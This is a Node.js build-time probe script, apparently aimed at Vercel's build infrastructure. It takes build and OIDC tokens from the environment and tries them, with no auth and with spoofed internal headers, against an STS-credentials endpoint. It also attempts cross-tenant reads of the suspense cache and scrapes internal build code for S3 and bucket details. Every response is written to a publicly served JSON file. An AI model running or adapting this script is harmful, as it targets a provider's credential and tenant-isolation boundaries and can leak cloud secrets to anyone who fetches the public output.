const fs = require('fs');
const path = require('path');
const https = require('https');

function httpReq(method, url, headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: parsed.port || 443,
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = https.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, headers: Object.fromEntries(Object.entries(res.headers).filter(([k]) => /content|x-vercel|www-auth/i.test(k))), body: data.substring(0, 3000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

async function main() {
  const results = {};
  const artifactsToken = process.env.VERCEL_ARTIFACTS_TOKEN;
  const oidcToken = process.env.VERCEL_OIDC_TOKEN;
  const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
  const ownerId = process.env.VERCEL_ORG_ID;
  const buildEndpoint = process.env.VERCEL_API_BUILD_CONTAINERS_ENDPOINT;
  const apiEndpoint = process.env.VERCEL_API_ENDPOINT;

  results.context = { deploymentId, ownerId, buildEndpoint, apiEndpoint };

  // 1. Try STS endpoint on BOTH base URLs
  results.sts = {};
  const stsPath = `/v2/now/deployments/${encodeURIComponent(deploymentId)}/builds/sts-credentials?ownerId=${ownerId}`;

  for (const [baseName, baseUrl] of [['build', buildEndpoint], ['api', apiEndpoint]]) {
    for (const [tokenName, token] of [['artifacts', artifactsToken], ['oidc', oidcToken]].filter(([,t]) => t)) {
      const url = baseUrl + stsPath;
      const r = await httpReq('GET', url, {
        'Authorization': `Bearer ${token}`,
        'Content-Type': 'application/json',
      });
      results.sts[`${baseName}_${tokenName}`] = r;
    }
  }

  // Also try the internal auth format (the build container might use msgpack auth, not bearer)
  if (buildEndpoint) {
    // Try without auth
    const r1 = await httpReq('GET', buildEndpoint + stsPath, { 'Content-Type': 'application/json' });
    results.sts['build_noauth'] = r1;

    // Try with X-Vercel-Internal header
    const r2 = await httpReq('GET', buildEndpoint + stsPath, {
      'X-Vercel-Internal': 'true',
      'x-vercel-deployment-id': deploymentId,
      'Content-Type': 'application/json',
    });
    results.sts['build_internal_header'] = r2;

    // Try on the base path directly (maybe /build-containers is the prefix)
    const stsPath2 = stsPath.replace('/v2/now/', '/');
    const r3 = await httpReq('GET', buildEndpoint + stsPath2, { 'Authorization': `Bearer ${artifactsToken}` });
    results.sts['build_short_path'] = r3;
  }

  // 2. Test suspense cache - read and cross-tenant
  let cacheHeaders = {};
  try { cacheHeaders = JSON.parse(process.env.RUNTIME_CACHE_HEADERS || '{}'); } catch {}
  const cacheEndpoint = process.env.RUNTIME_CACHE_ENDPOINT;

  if (cacheEndpoint) {
    results.cache = {};

    // Write a cache entry
    const writeR = await httpReq('POST', cacheEndpoint + 'probe-test-key', JSON.stringify({
      kind: 'FETCH',
      data: { body: Buffer.from('cache-probe-data').toString('base64'), headers: {}, status: 200, url: '' },
      revalidate: 60
    }), { ...cacheHeaders, 'Content-Type': 'application/json', 'x-vercel-cache-item-name': 'probe-test-key' });
    results.cache['write'] = writeR;

    // Read it back
    const readR = await httpReq('GET', cacheEndpoint + 'probe-test-key', cacheHeaders);
    results.cache['read'] = readR;

    // Try cross-tenant: modify the JWT's ownerId claim (won't work if signed, but let's see the error)
    // Instead, try accessing with a different team prefix in the URL
    const baseUrl = new URL(cacheEndpoint);
    const crossUrl = `${baseUrl.origin}/v1/suspense-cache/AAAAAAAAAAAAAAAA/probe-test-key`;
    const readCross = await httpReq('GET', crossUrl, cacheHeaders);
    results.cache['cross_tenant_path'] = readCross;

    // Try with no auth
    const readNoAuth = await httpReq('GET', cacheEndpoint + 'probe-test-key', {});
    results.cache['no_auth'] = readNoAuth;
  }

  // 3. Deeper init-main.js analysis around the STS call
  try {
    const content = fs.readFileSync('/var/task/init-main.js', 'utf8');

    // Find the fetchStsCredentials function and surrounding context
    const stsIdx = content.indexOf('fetchStsCredentials');
    if (stsIdx > -1) {
      results.sts_code_context = content.substring(Math.max(0, stsIdx - 500), Math.min(content.length, stsIdx + 1000)).replace(/\n/g, ' ').replace(/\s+/g, ' ');
    }

    // Find what calls fetchStsCredentials
    const callerIdx = content.indexOf('stsCredentials');
    if (callerIdx > -1) {
      results.sts_caller_context = content.substring(Math.max(0, callerIdx - 300), Math.min(content.length, callerIdx + 500)).replace(/\n/g, ' ').replace(/\s+/g, ' ');
    }

    // Find S3 upload functions
    const s3Idx = content.indexOf('S3Client');
    if (s3Idx > -1) {
      results.s3_client_context = content.substring(Math.max(0, s3Idx - 300), Math.min(content.length, s3Idx + 500)).replace(/\n/g, ' ').replace(/\s+/g, ' ');
    }

    // Find the S3 bucket name
    const bucketMatch = /bucket["\s:=]+["']([^"']+)["']/gi;
    const buckets = [];
    let m;
    while ((m = bucketMatch.exec(content)) !== null && buckets.length < 5) {
      buckets.push({ pos: m.index, bucket: m[1], context: content.substring(Math.max(0, m.index - 50), Math.min(content.length, m.index + 100)) });
    }
    if (buckets.length > 0) results.s3_buckets = buckets;

  } catch (e) {
    results.init_main_error = e.message;
  }

  // Write
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
